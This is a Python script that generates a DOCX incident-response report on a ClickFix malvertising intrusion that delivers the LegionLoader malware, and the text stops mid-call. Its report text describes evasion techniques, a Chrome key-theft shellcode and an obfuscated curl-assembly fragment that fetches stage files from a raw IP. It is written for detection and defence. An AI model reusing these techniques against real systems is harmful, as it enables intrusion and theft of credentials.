#!/usr/bin/env python3
"""
Master End-to-End DFIR & Malware Analysis DOCX Builder (Phases 1 through 13)
Case: CASE-2026-12-19-CLICKFIX-FRAMEXTV
Output: final_docx_deliverable/DFIR_END_TO_END_REPORT_CLICKFIX_FRAMEXTV_LEGIONLOADER_FINAL.docx
"""
import csv
import os
import hashlib
import docx
from docx import Document
from docx.shared import Inches, Pt, RGBColor
from docx.enum.text import WD_ALIGN_PARAGRAPH
from docx.enum.table import WD_TABLE_ALIGNMENT, WD_ALIGN_VERTICAL
from docx.oxml import OxmlElement, parse_xml
from docx.oxml.ns import qn, nsdecls

BASE = os.environ.get("CASE_DIR", ".")
PUB = f"{BASE}/publication_dfir_report_v11"
OUT_DIR = os.environ.get("OUT_DIR", f"{BASE}/final_docx_deliverable")
OUT_DOCX = f"{OUT_DIR}/DFIR_END_TO_END_REPORT_CLICKFIX_FRAMEXTV_LEGIONLOADER_FINAL.docx"

NAVY = RGBColor(0x0F, 0x17, 0x2A)
BLUE = RGBColor(0x1E, 0x3A, 0x8A)
CRIMSON = RGBColor(0x99, 0x1B, 0x1B)
SLATE = RGBColor(0x47, 0x55, 0x69)
BODY = RGBColor(0x1E, 0x29, 0x3B)
WHITE = RGBColor(0xFF, 0xFF, 0xFF)


def set_cell_shading(cell, fill_hex):
    tcPr = cell._tc.get_or_add_tcPr()
    shd = parse_xml(f'<w:shd {nsdecls("w")} w:fill="{fill_hex}"/>')
    tcPr.append(shd)


def set_cell_margins(cell, top=60, bottom=60, left=100, right=100):
    tcPr = cell._tc.get_or_add_tcPr()
    tcMar = OxmlElement('w:tcMar')
    for m, val in [('top', top), ('bottom', bottom), ('left', left), ('right', right)]:
        node = OxmlElement(f'w:{m}')
        node.set(qn('w:w'), str(val))
        node.set(qn('w:type'), 'dxa')
        tcMar.append(node)
    tcPr.append(tcMar)


def set_table_borders(table, color="CBD5E1", sz="4"):
    tblPr = table._tbl.tblPr
    borders = parse_xml(
        f'<w:tblBorders {nsdecls("w")}>'
        f'<w:top w:val="single" w:sz="{sz}" w:space="0" w:color="{color}"/>'
        f'<w:bottom w:val="single" w:sz="{sz}" w:space="0" w:color="{color}"/>'
        f'<w:insideH w:val="single" w:sz="{sz}" w:space="0" w:color="{color}"/>'
        f'<w:left w:val="none"/>'
        f'<w:right w:val="none"/>'
        f'<w:insideV w:val="single" w:sz="2" w:space="0" w:color="E2E8F0"/>'
        f'</w:tblBorders>'
    )
    tblPr.append(borders)


def prevent_row_split(row):
    trPr = row._tr.get_or_add_trPr()
    trPr.append(OxmlElement('w:cantSplit'))


def set_repeat_header(row):
    trPr = row._tr.get_or_add_trPr()
    trPr.append(OxmlElement('w:tblHeader'))


def add_page_number_fields(run):
    fldChar1 = parse_xml(r'<w:fldChar %s w:fldCharType="begin"/>' % nsdecls('w'))
    instrText = parse_xml(r'<w:instrText %s xml:space="preserve"> PAGE </w:instrText>' % nsdecls('w'))
    fldChar2 = parse_xml(r'<w:fldChar %s w:fldCharType="separate"/>' % nsdecls('w'))
    fldChar3 = parse_xml(r'<w:fldChar %s w:fldCharType="end"/>' % nsdecls('w'))
    run._r.append(fldChar1)
    run._r.append(instrText)
    run._r.append(fldChar2)
    run._r.append(fldChar3)


def add_numpages_fields(run):
    fldChar1 = parse_xml(r'<w:fldChar %s w:fldCharType="begin"/>' % nsdecls('w'))
    instrText = parse_xml(r'<w:instrText %s xml:space="preserve"> NUMPAGES </w:instrText>' % nsdecls('w'))
    fldChar2 = parse_xml(r'<w:fldChar %s w:fldCharType="separate"/>' % nsdecls('w'))
    fldChar3 = parse_xml(r'<w:fldChar %s w:fldCharType="end"/>' % nsdecls('w'))
    run._r.append(fldChar1)
    run._r.append(instrText)
    run._r.append(fldChar2)
    run._r.append(fldChar3)


def add_h1(doc, text):
    p = doc.add_paragraph()
    p.paragraph_format.space_before = Pt(14)
    p.paragraph_format.space_after = Pt(6)
    p.paragraph_format.keep_with_next = True
    pPr = p._p.get_or_add_pPr()
    pBdr = parse_xml(f'<w:pBdr {nsdecls("w")}><w:bottom w:val="single" w:sz="12" w:space="4" w:color="1E3A8A"/></w:pBdr>')
    pPr.append(pBdr)
    r = p.add_run(text)
    r.font.name = "Calibri"
    r.font.size = Pt(16)
    r.font.bold = True
    r.font.color.rgb = NAVY
    return p


def add_h2(doc, text):
    p = doc.add_paragraph()
    p.paragraph_format.space_before = Pt(11)
    p.paragraph_format.space_after = Pt(4)
    p.paragraph_format.keep_with_next = True
    r = p.add_run(text)
    r.font.name = "Calibri"
    r.font.size = Pt(12.5)
    r.font.bold = True
    r.font.color.rgb = BLUE
    return p


def add_h3(doc, text):
    p = doc.add_paragraph()
    p.paragraph_format.space_before = Pt(8)
    p.paragraph_format.space_after = Pt(2)
    p.paragraph_format.keep_with_next = True
    r = p.add_run(text)
    r.font.name = "Calibri"
    r.font.size = Pt(11)
    r.font.bold = True
    r.font.color.rgb = CRIMSON
    return p


def add_p(doc, text, bold_prefix=None, space_after=5):
    p = doc.add_paragraph()
    p.paragraph_format.space_before = Pt(0)
    p.paragraph_format.space_after = Pt(space_after)
    p.paragraph_format.line_spacing = 1.15
    if bold_prefix:
        rb = p.add_run(bold_prefix)
        rb.font.name = "Calibri"
        rb.font.size = Pt(10)
        rb.font.bold = True
        rb.font.color.rgb = NAVY
    r = p.add_run(text)
    r.font.name = "Calibri"
    r.font.size = Pt(10)
    r.font.color.rgb = BODY
    return p


def add_bullet(doc, bold_prefix, text):
    p = doc.add_paragraph(style='List Bullet')
    p.paragraph_format.space_before = Pt(1)
    p.paragraph_format.space_after = Pt(3)
    p.paragraph_format.line_spacing = 1.12
    if bold_prefix:
        rb = p.add_run(bold_prefix)
        rb.font.name = "Calibri"
        rb.font.size = Pt(10)
        rb.font.bold = True
        rb.font.color.rgb = NAVY
    r = p.add_run(text)
    r.font.name = "Calibri"
    r.font.size = Pt(10)
    r.font.color.rgb = BODY
    return p


def add_callout(doc, title, text, border_hex="1E3A8A", fill_hex="F1F5F9"):
    tbl = doc.add_table(rows=1, cols=1)
    tbl.alignment = WD_TABLE_ALIGNMENT.CENTER
    cell = tbl.cell(0, 0)
    cell.width = Inches(6.7)
    set_cell_shading(cell, fill_hex)
    set_cell_margins(cell, top=90, bottom=90, left=140, right=120)
    tcPr = cell._tc.get_or_add_tcPr()
    tcPr.append(parse_xml(
        f'<w:tcBorders {nsdecls("w")}>'
        f'<w:left w:val="single" w:sz="24" w:space="0" w:color="{border_hex}"/>'
        f'<w:top w:val="none"/><w:right w:val="none"/><w:bottom w:val="none"/>'
        f'</w:tcBorders>'
    ))
    p = cell.paragraphs[0]
    p.paragraph_format.space_after = Pt(2)
    rt = p.add_run(title + "\n")
    rt.font.name = "Calibri"; rt.font.size = Pt(10); rt.font.bold = True; rt.font.color.rgb = NAVY
    rb = p.add_run(text)
    rb.font.name = "Calibri"; rb.font.size = Pt(9.5); rb.font.color.rgb = BODY
    prevent_row_split(tbl.rows[0])
    sp = doc.add_paragraph()
    sp.paragraph_format.space_after = Pt(3)


def add_code_block(doc, code_text, title=None):
    tbl = doc.add_table(rows=1, cols=1)
    tbl.alignment = WD_TABLE_ALIGNMENT.CENTER
    cell = tbl.cell(0, 0)
    cell.width = Inches(6.7)
    set_cell_shading(cell, "F8FAFC")
    set_cell_margins(cell, top=70, bottom=70, left=120, right=100)
    tcPr = cell._tc.get_or_add_tcPr()
    tcPr.append(parse_xml(
        f'<w:tcBorders {nsdecls("w")}>'
        f'<w:left w:val="single" w:sz="16" w:space="0" w:color="334155"/>'
        f'<w:top w:val="single" w:sz="4" w:space="0" w:color="E2E8F0"/>'
        f'<w:right w:val="single" w:sz="4" w:space="0" w:color="E2E8F0"/>'
        f'<w:bottom w:val="single" w:sz="4" w:space="0" w:color="E2E8F0"/>'
        f'</w:tcBorders>'
    ))
    p = cell.paragraphs[0]
    p.paragraph_format.space_after = Pt(0)
    p.paragraph_format.line_spacing = 1.05
    if title:
        rt = p.add_run(title + "\n")
        rt.font.name = "Calibri"; rt.font.size = Pt(9); rt.font.bold = True; rt.font.color.rgb = BLUE
    rc = p.add_run(code_text)
    rc.font.name = "DejaVu Sans Mono"
    rc.font.size = Pt(7.8)
    rc.font.color.rgb = NAVY
    prevent_row_split(tbl.rows[0])
    sp = doc.add_paragraph()
    sp.paragraph_format.space_after = Pt(3)


def add_styled_table(doc, headers, rows, col_widths=None, font_size=8.2):
    tbl = doc.add_table(rows=len(rows) + 1, cols=len(headers))
    tbl.alignment = WD_TABLE_ALIGNMENT.CENTER
    set_table_borders(tbl)
    # Header row
    hdr_row = tbl.rows[0]
    set_repeat_header(hdr_row)
    prevent_row_split(hdr_row)
    for j, h in enumerate(headers):
        cell = hdr_row.cells[j]
        if col_widths: cell.width = Inches(col_widths[j])
        set_cell_shading(cell, "0F172A")
        set_cell_margins(cell, top=65, bottom=65, left=80, right=80)
        cell.vertical_alignment = WD_ALIGN_VERTICAL.CENTER
        p = cell.paragraphs[0]
        p.paragraph_format.space_after = Pt(0)
        r = p.add_run(str(h))
        r.font.name = "Calibri"; r.font.size = Pt(font_size); r.font.bold = True; r.font.color.rgb = WHITE
    # Body rows
    for i, row_vals in enumerate(rows):
        row = tbl.rows[i + 1]
        prevent_row_split(row)
        bg = "F8FAFC" if i % 2 == 1 else "FFFFFF"
        for j, val in enumerate(row_vals):
            cell = row.cells[j]
            if col_widths: cell.width = Inches(col_widths[j])
            set_cell_shading(cell, bg)
            set_cell_margins(cell, top=50, bottom=50, left=80, right=80)
            p = cell.paragraphs[0]
            p.paragraph_format.space_after = Pt(0)
            p.paragraph_format.line_spacing = 1.08
            r = p.add_run(str(val))
            r.font.name = "Calibri"; r.font.size = Pt(font_size); r.font.color.rgb = BODY
            if j == 0:
                r.font.bold = True
    sp = doc.add_paragraph()
    sp.paragraph_format.space_after = Pt(4)
    return tbl


def add_figure(doc, img_path, caption, width_in=6.4):
    if not os.path.exists(img_path):
        add_p(doc, f"[Missing image: {img_path}]")
        return
    p = doc.add_paragraph()
    p.alignment = WD_ALIGN_PARAGRAPH.CENTER
    p.paragraph_format.space_before = Pt(4)
    p.paragraph_format.space_after = Pt(2)
    p.paragraph_format.keep_with_next = True
    p.add_run().add_picture(img_path, width=Inches(width_in))
    pc = doc.add_paragraph()
    pc.alignment = WD_ALIGN_PARAGRAPH.CENTER
    pc.paragraph_format.space_before = Pt(0)
    pc.paragraph_format.space_after = Pt(8)
    r = pc.add_run(caption)
    r.font.name = "Calibri"; r.font.size = Pt(8.8); r.font.italic = True; r.font.color.rgb = SLATE


def build():
    doc = Document()
    doc.core_properties.author = "Sentinel-0x DFIR Portfolio"
    doc.core_properties.title = "CASE-2026-12-19-CLICKFIX-FRAMEXTV End-to-End DFIR & RE Report"
    doc.core_properties.comments = "Sanitized public DFIR case study (isolated FLARE-VM lab environment)"

    # Page Setup (A4, clean margins)
    sec = doc.sections[0]
    sec.page_width = Inches(8.27)
    sec.page_height = Inches(11.69)
    sec.left_margin = Inches(0.75)
    sec.right_margin = Inches(0.75)
    sec.top_margin = Inches(0.75)
    sec.bottom_margin = Inches(0.75)
    sec.different_first_page_header_footer = True

    # Running Header & Footer (pages 2+)
    hp = sec.header.paragraphs[0]
    hp.alignment = WD_ALIGN_PARAGRAPH.RIGHT
    hr = hp.add_run("CASE-2026-12-19-CLICKFIX-FRAMEXTV  |  End-to-End DFIR & Malware Analysis Report  |  TLP:AMBER+STRICT")
    hr.font.name = "Calibri"; hr.font.size = Pt(8); hr.font.color.rgb = SLATE

    fp = sec.footer.paragraphs[0]
    fp.alignment = WD_ALIGN_PARAGRAPH.RIGHT
    fr1 = fp.add_run("Sentinel-0x DFIR & Adversary Emulation Lab   |   Page ")
    fr1.font.name = "Calibri"; fr1.font.size = Pt(8); fr1.font.color.rgb = SLATE
    add_page_number_fields(fp.add_run())
    fr2 = fp.add_run(" of ")
    fr2.font.name = "Calibri"; fr2.font.size = Pt(8); fr2.font.color.rgb = SLATE
    add_numpages_fields(fp.add_run())
    for run in fp.runs:
        run.font.name = "Calibri"; run.font.size = Pt(8); run.font.color.rgb = SLATE

    # =========================================================================
    # COVER PAGE
    # =========================================================================
    banner = doc.add_table(rows=1, cols=1)
    banner.alignment = WD_TABLE_ALIGNMENT.CENTER
    c = banner.cell(0, 0)
    c.width = Inches(6.77)
    set_cell_shading(c, "0F172A")
    set_cell_margins(c, top=220, bottom=220, left=200, right=200)
    bp = c.paragraphs[0]
    bp.paragraph_format.space_after = Pt(6)
    r0 = bp.add_run("DIGITAL FORENSICS & INCIDENT RESPONSE (DFIR) INVESTIGATION REPORT\n")
    r0.font.name = "Calibri"; r0.font.size = Pt(10); r0.font.bold = True; r0.font.color.rgb = RGBColor(0x38, 0xBD, 0xF8)
    r1 = bp.add_run("From Streaming Malvertising to LegionLoader:\nEnd-to-End Investigation of a 7-Stage ClickFix Intrusion\nOriginating at framextv[.]app")
    r1.font.name = "Calibri"; r1.font.size = Pt(21); r1.font.bold = True; r1.font.color.rgb = WHITE
    bp2 = c.add_paragraph()
    bp2.paragraph_format.space_before = Pt(8)
    bp2.paragraph_format.space_after = Pt(0)
    r2 = bp2.add_run("Consolidated Technical Publication — Phases 1 through 13 (Initial Access, Multi-Stage Malware RE, Disk/NTFS/Memory Forensics, Passive OSINT Pivoting, Validated Detections, and Defensive Hardening)")
    r2.font.name = "Calibri"; r2.font.size = Pt(10.5); r2.font.color.rgb = RGBColor(0xCB, 0xD5, 0xE1)

    sp = doc.add_paragraph(); sp.paragraph_format.space_after = Pt(12)

    add_styled_table(doc, ["Report Metadata Field", "Verified Value"], [
        ["Case Identifier", "CASE-2026-12-19-CLICKFIX-FRAMEXTV"],
        ["Classification / Handling", "TLP:AMBER+STRICT (Internal SOC / DFIR / Threat Intelligence)"],
        ["Date Completed", "2026-12-19 (UTC & Normalized UTC+7)"],
        ["Alert Trigger", "CrowdStrike Falcon EDR ClickFix Alert involving domain framextv[.]app"],
        ["Attributed Malware Family", "LegionLoader (aliases: Satacom, CurlyGate) + Embedded Stage-7 Chrome ABE Bypass Shellcode"],
        ["Threat Actor Attribution", "Unknown (Unattributed financially motivated eCrime operator; no APT attribution claimed)"],
        ["Analytic Confidence (ICD 203)", "High Confidence (All 7 stages unpacked & triangulated across browser, PCAP, EVTX, NTFS, RAM)"],
        ["Risk Triage (CVSS v4 / SSVC)", "CVSS v4.0 Equivalent 8.7 (High) | EPSS Contextual >90% Active | CISA SSVC Decision: ACT"],
        ["Lab Reconstruction Host", "DESKTOP-HS743MH (Windows 10 Pro x64 Build 19045.2965, user ft, UTC+7, hostonly isolated)"],
        ["Investigation Coverage", "Phases 1–13 Unified (including Raw $MFT, $UsnJrnl:$J, RunMRU, Prefetch, Live RWX malfind, 0/4,102 System32 YARA FP Benchmark)"],
    ], col_widths=[2.1, 4.67], font_size=9.2)

    add_callout(
        doc,
        "Evidentiary Discipline & Redaction Notice",
        "This report separates four epistemic categories throughout: [OBSERVED] directly recorded in lab artifacts; "
        "[ANALYST INTERPRETATION] technical deduction from disassembly/logs; [THREAT INTEL ENRICHMENT] passive external OSINT; "
        "and [UNVERIFIED HYPOTHESIS] unexecuted follow-on C2 actions contained by FakeNet-NG. All screenshots and command outputs "
        "are genuine and unaltered. Zero production victim PII or organizational credentials are present.",
        border_hex="991B1B", fill_hex="FEF2F2"
    )

    doc.add_page_break()

    # =========================================================================
    # SECTION 1: KEY TAKEAWAYS & EXECUTIVE SUMMARY
    # =========================================================================
    add_h1(doc, "1. Executive Summary & Key Takeaways")
    add_p(doc,
        "On 2026-12-19, an end-to-end Digital Forensics and Incident Response (DFIR) investigation, multi-stage malware reverse engineering effort, "
        "and detection engineering campaign was conducted following a CrowdStrike Falcon EDR ClickFix alert tied to the streaming website framextv[.]app. "
        "Using a hardened, network-isolated VMware Workstation FLARE-VM (DESKTOP-HS743MH, Windows 10 Pro x64 Build 19045.2965), the full intrusion "
        "was captured live from initial browsing through all seven payload and obfuscation layers, validated across host event logs, disk/NTFS structures "
        "($MFT, $UsnJrnl:$J, RunMRU, Prefetch, SRUDB.dat, ShimCache, BAM), decrypted HTTPS traffic, and live active Volatility 3 memory dumps."
    )

    add_h2(doc, "1.1 Five Key Takeaways")
    add_bullet(doc, "1. Malvertising TDS & Server-Side Gated TinyGo WASM ClickFix Lure: ",
        "framextv[.]app (registered 2026-12-18 via Hostinger, fronted by Cloudflare with OVH origin edges 51.79.84[.]18 and 57.129.186[.]224) "
        "embeds anti-inspection (disable-devtool) and Ad-Maven popunder scripts (d7oc8z3lu6svo.cloudfront[.]net/?lzcod=1736074 & 1736075). "
        "Headless browsers were filtered by FingerprintJS; interactive Windows Chrome triggered a 4-hop redirect chain ending at "
        "8v1mow.otakumediaconsult[.]bond, where a TinyGo WebAssembly module (clickfix_inner_1_0.wasm, main.calcHash HMAC-SHA256) and "
        "dual FingerprintJS + ThumbmarkJS + IPv4/IPv6 telemetry gated server-side release of a 222-byte obfuscated CMD clipboard payload.")
    add_bullet(doc, "2. Decimal IPv4 Staging Evades DNS, While PowerShell EID 4104 Defeats Multi-Layer Obfuscation: ",
        "The clipboard command dynamically assembles curl via batch variable slicing (set w=cu& set s=rl& call %w%%s%) and fetches tak.txt and J68.ps1 "
        "from decimal IP 1578783670 (94.26.83[.]182, AS207043, Caddy/Go), generating zero DNS telemetry. However, PowerShell Script Block Logging (Event ID 4104) "
        "automatically captured the entire 24,844-byte decoded Stage-2 script (Oaiajfwnvn), defeating 16-word dictionary nibble encoding and CreateDelegate reflection.")
    add_bullet(doc, "3. Six-Stage Packing, Halo's Gate Syscalls, and VMware SVGA Anti-VM Conceal LegionLoader: ",
        "Stage-2 renders a fake dark-mode Cloudflare WPF decoy (CloudTrust Auth, #F38020) while compiling an ephemeral C# P/Invoke DLL (0vuvzfdl.dll via csc.exe -> cvtres.exe, "
        "recovered in RAM via Volatility 3 psscan and on disk across 69 NTFS $UsnJrnl:$J create-to-delete records). Stage-3 (PIC CRC32/XTEA), Stage-4 (8.32 MB bloated MinGW crypter "
        "Routine Viewer Pro with an 8 KB RWX Halo's Gate NTDLL hook-check stub checking 4c 8b d1 b8 caught live by Volatility 3 malfind), and Stage-5 (VMware SVGA PCI\\VEN_15AD check "
        "causing clean Exit Status 0 + CryptoAPI CALG_AES_256 + full byte reversal) wrap the final PE64 payload.")
    add_bullet(doc, "4. Live Stage-6 LegionLoader Beacon Decrypted Verbatim & Embedded Stage-7 Chrome ABE Bypass Uncovered: ",
        "Bypassing Stage-5 anti-VM exposed Stage-6 (stage6_final_malware.exe, compiled 2026-12-14 21:46:41 UTC) beaconing over HTTPS POST /nfront.php to "
        "goldeneggnovato[.]com (45.155.69[.]216, Nginx; co-hosted with tophelmetcams[.]com and cantrimbaskets[.]com) using hardcoded legacy Vivaldi UA (Vivaldi/5.3.2679.68) "
        "and Windows WinHTTP JA3 (a0e9f5d64349fb13191bc781f81f42e1). Manual disassembly refuted a capa HC-128 false positive (triggered by SHA-256 0x140038420), proved C2 uses "
        "RC4 (0x140037ca0) to transmit JSON host telemetry ({\"44EFF14D\": \"Windows 10.0.19045\", \"23811AAC\": \"C7070664\", \"34585126\": 3639706137, \"998012F2\": \"0\", \"A17BA684\": false}), "
        "and unpacked an embedded 6,640-byte 48-round Feistel Stage-7 shellcode targeting Google Chrome IElevator COM (v1 & v2 IIDs) over \\\\.\\pipe\\<GUID> (SDDL D:(A;;GA;;;WD)).")
    add_bullet(doc, "5. Empirically Validated Multi-Layer Detections & Preventive Hardening: ",
        "All 7 custom YARA rules scored 7/7 true positives across stages, matched Stage-5 live in Volatility 3 dumped RAM, and achieved 0 / 4,102 false positives (0.000% FP rate in 4.94s) "
        "against genuine C:\\Windows\\System32 EXE/DLL binaries. Combined with disabling Win+R (HKCU\\...\\Explorer\\NoRun = 1, MITRE D3FEND D3-EAL), PowerShell CLM/4104, decimal-IP curl rules, "
        "and WinHTTP JA3 / Vivaldi UA mismatch hunting, defenders can both block and detect this chain with near-zero noise.")

    add_h2(doc, "1.2 Risk Prioritization & Vulnerability Triage (CVSS v4.0 + EPSS + CISA SSVC)")
    add_styled_table(doc, ["Framework", "Rating / Decision", "Technical Justification"], [
        ["CVSS v4.0 Threat Vector", "8.7 High (AV:N/AC:L/AT:N/PR:N/UI:A/VC:H/VI:H/VA:H/SC:H/SI:H/SA:H)", "Network-delivered malvertising requiring active user interaction (Win+R paste) yielding arbitrary user-context code execution, Chrome v20 ABE master-key theft, and modular loader deployment."],
        ["EPSS Contextual Equivalent", ">90% Active 30-Day Exploitation Likelihood", "ClickFix fake-CAPTCHA campaigns distributing LegionLoader/stealers are among the highest-frequency active enterprise initial-access vectors in 2025-2026 (Threat Intelligence context)."],
        ["CISA SSVC Decision", "ACT (Immediate Priority)", "Exploitation: Active; Automatable: No (User-Assisted); Technical Impact: Total; Mission Prevalence: High across all Windows workstations with browser + Win+R access."],
    ], col_widths=[1.6, 2.0, 3.17], font_size=8.6)

    # =========================================================================
    # SECTION 2: CASE SUMMARY & LAB ARCHITECTURE
    # =========================================================================
    add_h1(doc, "2. Case Summary, Lab Readiness & Investigation Scope")
    add_p(doc,
        "Following the initial CrowdStrike alert, the FLARE-VM hypervisor environment (<HOME>/flare/flare.vmx) was recovered from a prior host crash "
        "(5 stale .lck directories cleared, cleanly reverted to fresh flare sysmon), audited, and hardened before any live web contact. Host-guest clipboard sharing, "
        "drag-and-drop, and HGFS shared folders were disabled in flare.vmx (pre-hardening backup preserved). Guest telemetry was expanded to Sysmon64 v15.22 (256 MB), "
        "Windows Security Process Creation auditing (Success and Failure + ProcessCreationIncludeCmdLine_Enabled=1, 64 MB), PowerShell Script Block Logging (4104), "
        "Module Logging (*), and Transcription (64 MB)."
    )
    add_p(doc,
        "To eliminate any risk of C2 leakage or accidental egress, the investigation followed a strict four-phase isolation boundary: (1) Phase 2 live browsing of "
        "framextv[.]app ran inside hardened NAT FLARE-VM with genuine non-headless interactive Chrome + SSLKEYLOGFILE + Dumpcap; (2) Stage-1 and Stage-3 samples were fetched "
        "without execution; (3) All dynamic detonations (Run-1 full ClickFix chain, Run-2 direct Stage-6 LegionLoader, Run-3b authentic Win+R + Prefetch + $MFT + System32 YARA benchmark, "
        "and Run-4 live RWX memory snapshot) ran strictly inside hostonly air-gapped FLARE-VM behind FakeNet-NG; and (4) All 8+ VMware snapshots and ISO/IEC 27037 SHA-256 manifests "
        "were preserved read-only."
    )
    add_p(doc,
        "What Remains Unknown by Design: Because Stage-6 ran strictly air-gapped behind FakeNet-NG, it received dummy HTML instead of RC4-encrypted C2 tasking and exited with an "
        "access violation (0xC0000005). The specific follow-on secondary payload served by live goldeneggnovato[.]com/nfront.php on bare-metal internet-connected victims was "
        "intentionally not retrieved. Production enterprise impact requires direct verification inside the affected CrowdStrike and IdP tenants.",
        bold_prefix="Scope & Assessment Boundaries: "
    )

    add_styled_table(doc, ["VMware Snapshot", "Network Mode", "Memory Image (.vmem)", "Forensic Lab Purpose"], [
        ["clickfix-clean-hardened", "NAT", "flare-Snapshot6.vmem (2.0 GB)", "Hardened VMX + Sysmon/4688/4104 baseline"],
        ["clickfix-clean-interactive", "NAT", "flare-Snapshot7.vmem (2.0 GB)", "AutoAdminLogon interactive desktop for Phase 2 Chrome capture"],
        ["clickfix-isolated-ready", "Host-Only", "flare-Snapshot8.vmem (2.0 GB)", "Air-gapped detonation rollback baseline"],
        ["clickfix-post-detonation", "Host-Only", "flare-Snapshot11.vmem (609 MB zst)", "Run-1 post-ClickFix RAM (Vol3 psscan csc.exe/cvtres.exe) + $MFT + $UsnJrnl"],
        ["clickfix-stage6-live", "Host-Only", "flare-Snapshot12.vmem (616 MB zst)", "Run-2 Stage-6 LegionLoader C2 beacon + FakeNet netscan"],
        ["clickfix-phase13-rwx-live", "Host-Only", "flare-Snapshot13.vmem (532 MB zst)", "Live active RWX Stage-5 shellcode + Halo's Gate stub in RAM (Vol3 malfind)"],
    ], col_widths=[1.75, 0.85, 1.85, 2.32], font_size=8.3)

    # =========================================================================
    # SECTION 3: DIAMOND MODEL & CYBER KILL CHAIN
    # =========================================================================
    add_h1(doc, "3. Diamond Model of Intrusion Analysis & Cyber Kill Chain")
    add_figure(doc, f"{PUB}/visuals/diamond_model_graphic.png",
               "Figure 1: Diamond Model of Intrusion Analysis distinguishing Directly Observed Lab Relationships (solid blue) from Passive Threat Intelligence Associations (dashed yellow). Adversary remains Unknown.", width_in=6.2)

    add_styled_table(doc, ["Kill Chain Phase", "Observed / Reconstructed Activity", "Evidence Status"], [
        ["1. Reconnaissance", "Client-side FingerprintJS + ThumbmarkJS + TinyGo WASM main.calcHash (HMAC-SHA256) + dual-stack IPv4/IPv6 checks (icanhazip, ident.me, akamai, ipecho, seeip) + disable-devtool.", "[OBSERVED]"],
        ["2. Weaponization", "6-stage polymorphic loader pipeline + Stage-6 LegionLoader PE64 compiled 2026-12-14 21:46:41 UTC + embedded 48-round Feistel Stage-7 Chrome ABE shellcode.", "[OBSERVED]"],
        ["3. Delivery", "Ad-Maven popunder on framextv[.]app -> 4-hop TDS (werefilledwit[.]org -> tcliktrc[.]online -> mangatrafficpro[.]pics XOR -> 8v1mow.otakumediaconsult[.]bond) -> fake Cloudflare clipboard hijack.", "[OBSERVED]"],
        ["4. Exploitation", "Human-assisted ClickFix execution (T1204.004): victim pastes 222-byte obfuscated CMD command into Win+R (explorer.exe -> RunMRU -> cmd.exe).", "[OBSERVED]"],
        ["5. Installation", "Stages tak.txt & J68.ps1 in %TEMP%, compiles ephemeral 0vuvzfdl.dll via Add-Type, reflectively executes Stages 3-5 with Halo's Gate RWX stub; Stage-6 contains static RunOnce & hollowing capabilities.", "[OBSERVED] / [STATIC]"],
        ["6. Command & Control", "Direct HTTPS POST /nfront.php to goldeneggnovato[.]com (45.155.69[.]216) with WinHTTP JA3 a0e9f5d64349fb13191bc781f81f42e1, Vivaldi 5.3 UA, and 140-byte RC4-encrypted JSON check-in.", "[OBSERVED] (Sinkholed)"],
        ["7. Actions on Objectives", "Awaits RC4-encrypted C2 tasking to deploy .msi/.exe/PowerShell payloads or trigger embedded Stage-7 Google Chrome IElevator ABE master-key theft via \\\\.\\pipe\\<GUID>.", "[STATIC] / [CONTAINED]"],
    ], col_widths=[1.35, 4.35, 1.07], font_size=8.3)

    # =========================================================================
    # SECTION 4: END-TO-END TIMELINE (UTC & UTC+7)
    # =========================================================================
    add_h1(doc, "4. Master Incident Timeline (Original UTC & Normalized UTC+7)")
    add_p(doc,
        "Guest timezone was verified directly from SYSTEM\\ControlSet001\\Control\\TimeZoneInformation as N. Central Asia Standard Time (ActiveTimeBias = -420 minutes = UTC+7). "
        "EVTX logs, PCAPs, Chrome History conversions, BAM FILETIMEs, raw $MFT timestamps, pyscca Prefetch timestamps, and Volatility 3 outputs record UTC natively, whereas "
        "Process Monitor, FakeNet-NG filenames, and fsutil USN Journal CSV records use guest local UTC+7. All timestamps below preserve original values alongside normalized UTC+7."
    )
    add_figure(doc, f"{PUB}/visuals/attack_timeline_graphic.png",
               "Figure 2: High-Level End-to-End Attack Timeline Graphic spanning Weaponization (Dec 14) through Phase 2 Capture, Run-1 Anti-VM Abort, Run-2 Live Stage-6 C2, and Embedded Stage-7 Analysis.", width_in=6.45)

    # Load timeline CSV rows cleanly
    tl_rows = []
    with open(f"{PUB}/timeline/detailed_forensic_timeline.csv", encoding="utf-8") as f:
        for r in csv.DictReader(f):
            tl_rows.append([
                r["Original_Timestamp"], r["Normalized_Timestamp_UTC_Plus_7"],
                r["Process"], r["Event_Description"], r["Evidence_Source"]
            ])
    # Append Phase 12/13 verified Run-3b & Run-4 forensic milestones
    tl_rows.append(["2026-12-19 12:38:13.881 UTC", "2026-12-19 19:38:13.881 UTC+7", "explorer.exe (4348) -> cmd.exe (2740) -> curl.exe (5208)", "Run-3b authentic Win+R via Shell.Application.FileRun(): populates HKU\\...\\RunMRU (a), updates CMD.EXE & CURL.EXE Prefetch (ref TAK.TXT)", "Sysmon_Run3b.evtx + RunMRU + pyscca Prefetch"])
    tl_rows.append(["2026-12-19 12:46:15 UTC", "2026-12-19 19:46:15 UTC+7", "stage4_unpacked.exe (PID 6704)", "Run-4 live RWX snapshot (clickfix-phase13-rwx-live): Vol3 malfind dumps live Stage-5 RWX VAD (YARA MATCH) + 8 KB Halo's Gate stub (4c 8b d1 b8)", "flare-Snapshot13.vmem (Vol3 malfind --dump)"])

    add_styled_table(doc, ["Original Timestamp", "Normalized (UTC+7)", "Process", "Event Description", "Evidence Source"],
                     tl_rows, col_widths=[1.25, 1.25, 1.05, 2.12, 1.1], font_size=7.4)

    # =========================================================================
    # SECTION 5: INITIAL ACCESS & CLIENT-SIDE CLICKFIX ARCHITECTURE
    # =========================================================================
    add_h1(doc, "5. Initial Access & ClickFix Client-Side Architecture (Phase 2 & Phase 12)")
    add_p(doc,
        "Passive recon established that framextv[.]app was registered on 2026-12-18T08:20:33Z via HOSTINGER operations, UAB (IANA 1636) behind Cloudflare "
        "(104.21.43[.]247, 172.67.190[.]168; mirror framextv[.]xyz observed on urlscan.io). Certspotter CT logs exposed non-Cloudflare OVH Ubuntu edge servers "
        "edge1.framextv[.]app (51.79.84[.]18) and edge2.framextv[.]app (57.129.186[.]224, AS16276, OpenSSH 10.2p1). Its Vite bundle (index-aDj7TPog.js) integrates "
        "disable-devtool (redirecting DevTools sessions to about:blank) and injects two Ad-Maven popunder scripts from d7oc8z3lu6svo.cloudfront[.]net "
        "(?lzcod=1736074 = 451,481 B; ?lzcod=1736075 = 210,262 B; campaign ID 1737899)."
    )
    add_figure(doc, f"{PUB}/evidence_screenshots/EVD-01_framextv_home_annotated.png",
